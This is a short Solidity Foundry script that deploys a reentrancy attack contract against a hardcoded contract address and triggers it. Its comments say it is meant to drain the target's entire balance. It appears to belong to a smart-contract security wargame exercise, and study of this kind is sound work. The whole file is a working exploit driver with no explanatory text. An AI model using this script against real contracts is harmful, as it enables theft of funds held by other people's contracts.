//SPDX-License-Identifier: MIT

pragma solidity ^0.6.12;

import {Script, console} from "forge-std/Script.sol";
import "../../src/Re-entrancy/AttackReentrance.sol";

contract DeployAttackReentrance is Script {
    function run() public {
        //Replace with your instance address
        address payable targetContractAddress = payable(
            0xD582340219cA757459a4A5C9Bd8aD75eEd3211e5
        );

        //Set donation and attack amounts equal to the target balance to drain it completely
        uint256 singleAttackAmount = targetContractAddress.balance;

        vm.startBroadcast();
        //Ensure your account has sufficient funds for the attack
        if (msg.sender.balance < singleAttackAmount) {
            console.log("your account balance is not enough");
            return;
        }
        //Deploy the attack contract
        AttackReentrance attackReentrance = new AttackReentrance{
            value: singleAttackAmount
        }(targetContractAddress, singleAttackAmount);
        //Trigger the attack
        attackReentrance.attack();

        vm.stopBroadcast();

        console.log(
            "after attack, target contract balance is: ",
            targetContractAddress.balance
        );
    }
}
